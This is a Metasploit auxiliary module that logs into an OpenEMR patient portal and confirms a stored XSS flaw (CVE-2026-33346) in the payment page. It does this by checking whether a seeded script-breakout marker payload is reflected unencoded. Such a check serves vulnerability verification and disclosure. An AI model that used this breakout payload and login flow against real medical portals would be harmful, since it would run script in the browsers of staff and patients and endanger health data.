##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.2 Patient Portal Payment Stored XSS',
        'Description' => %q{
          Stored XSS (CWE-79) in the OpenEMR patient portal payment flow prior to 8.0.0.2. A portal
          payment submission is persisted through portal/lib/paylib.php (SaveAudit) into
          onsite_portal_activity.table_args, and portal/portal_payment.php renders it with a raw
          string concatenation into a <script> block:
          echo "<script>var jsondata='" . $edata['table_args'] . "';...". A payload containing
          </script> (or a quote) breaks out of the JS string and executes in the browser of whoever
          reviews the payment (staff or the portal patient). This module logs into the portal, reads
          a target payment record by recid, and confirms the stored payload is reflected verbatim
          (breaking out of the script context). Read-only; the record is a pre-seeded throwaway.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-33346']],
        'DisclosureDate' => '2026-03-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('USERNAME', [true, 'Portal login username', '']),
        OptString.new('PASSWORD', [true, 'Portal password', '']),
        OptString.new('EMAIL', [true, 'Portal patient email (sign-in email, if enforced)', '']),
        OptInt.new('RECID', [true, 'onsite_portal_activity id holding the seeded payload', 1]),
        OptString.new('MARKER', [true, 'The stored breakout marker to confirm', '</script><script>AMNDR33346XSS()</script>'])
      ]
    )
  end

  def merge_cookies(jar, res)
    res.get_cookies.to_s.split(';').each do |kv|
      k, v = kv.strip.split('=', 2)
      jar[k] = v if k && !k.empty? && !v.nil?
    end
    jar
  end

  def jar_str(jar)
    jar.map { |k, v| "#{k}=#{v}" }.join('; ')
  end

  def portal_login
    jar = {}
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'index.php'),
                           'vars_get' => { 'site' => datastore['SITE'] })
    return nil unless res

    merge_cookies(jar, res)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'get_patient_info.php'),
      'cookie' => jar_str(jar),
      'vars_post' => { 'uname' => datastore['USERNAME'], 'pass' => datastore['PASSWORD'],
                       'passaddon' => datastore['EMAIL'], 'languageChoice' => '1' }
    )
    return nil unless res

    if res.headers['Location'].to_s.include?('&w')
      print_error("Portal login failed (#{res.headers['Location'].to_s.split('index.php').last})")
      return nil
    end
    merge_cookies(jar, res)
    print_good('Portal login successful')
    jar_str(jar)
  end

  def run
    cookie = portal_login
    return if cookie.nil?

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'portal_payment.php'),
      'cookie' => cookie,
      'vars_get' => { 'site' => datastore['SITE'], 'recid' => datastore['RECID'].to_s }
    )
    unless res
      print_error('No response from portal_payment.php')
      return
    end

    body = res.body.to_s
    raw = body.include?(datastore['MARKER'])
    # the marker breaks out of  var jsondata='...'  — confirm it sits raw, not entity-encoded
    encoded = body.include?('&lt;/script&gt;') && !raw

    print_status("GET portal_payment.php?recid=#{datastore['RECID']} -> HTTP #{res.code}, len=#{body.length}")
    print_status("stored payload reflected verbatim (script breakout)=#{raw}")

    if raw
      print_good('CVE-2026-33346 confirmed - the stored payment payload is reflected verbatim into ' \
                 'the page, breaking out of the <script> var jsondata=\'...\' context. Stored XSS.')
      if (i = body.index('AMNDR33346'))
        print_line(body[[i - 30, 0].max, 80])
      end
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'portal_payment.php table_args stored XSS')
    else
      print_error("Not confirmed (marker not reflected raw#{encoded ? ' - it was entity-encoded' : ''})")
    end
  end
end
